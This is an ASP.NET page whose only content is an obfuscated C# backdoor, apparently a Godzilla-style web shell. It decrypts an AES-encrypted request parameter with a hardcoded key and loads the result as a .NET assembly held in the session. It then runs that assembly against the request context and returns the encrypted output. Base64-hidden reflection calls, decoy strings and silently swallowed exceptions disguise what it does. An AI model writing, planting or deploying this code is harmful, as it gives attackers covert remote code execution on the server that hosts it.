<%@ Page Language="C#" EnableSessionState="True"%><%try{
// b4fab8fc0f98
string slt="ef0a26"+"6865b6647d";
string frm="m3X"+"z";
string stg="asx_"+"s_2cc248";
string cfg="c7be81a9ebea";
byte[] prb=System.Text.Encoding.ASCII.GetBytes(slt);
System.Type snk=System.Type.GetType(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("U3lzdGVtLlJlZmxlY3Rpb24uQXNzZW1ibHksIG1zY29ybGli")));
System.Security.Cryptography.SymmetricAlgorithm opt=(System.Security.Cryptography.SymmetricAlgorithm)System.Type.GetType(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("U3lzdGVtLlNlY3VyaXR5LkNyeXB0b2dyYXBoeS5SaWpuZGFlbE1hbmFnZWQsIG1zY29ybGli"))).GetConstructor(new System.Type[0]).Invoke(new object[0]);
byte[] nod=System.Convert.FromBase64String(System.Convert.ToString(Context.Request[frm]));
nod=opt.CreateDecryptor(prb,prb).TransformFinalBlock(nod,0,nod.Length);
if(Context.Session[stg]==null){
Context.Session[stg]=snk.GetMethod(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("TG9hZA==")),new System.Type[]{typeof(byte[])}).Invoke(null,new object[]{nod});
}else{
object seg=snk.GetMethod(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("Q3JlYXRlSW5zdGFuY2U=")),new System.Type[]{typeof(string)}).Invoke(Context.Session[stg],new object[]{System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("TFk="))});
System.IO.MemoryStream src=new System.IO.MemoryStream();
seg.Equals(Context);
seg.Equals(src);
seg.Equals(nod);
seg.ToString();
byte[] tab=src.ToArray();
Context.Response.Write("2CC248B"+"EEDC8D33D");
Context.Response.Write(System.Convert.ToBase64String(opt.CreateEncryptor(prb,prb).TransformFinalBlock(tab,0,tab.Length)));
Context.Response.Write("8D5A08FD4F2F453"+"7");
}
if(cfg.Length<0){Context.Response.Write("");}
}catch(System.Exception){}%>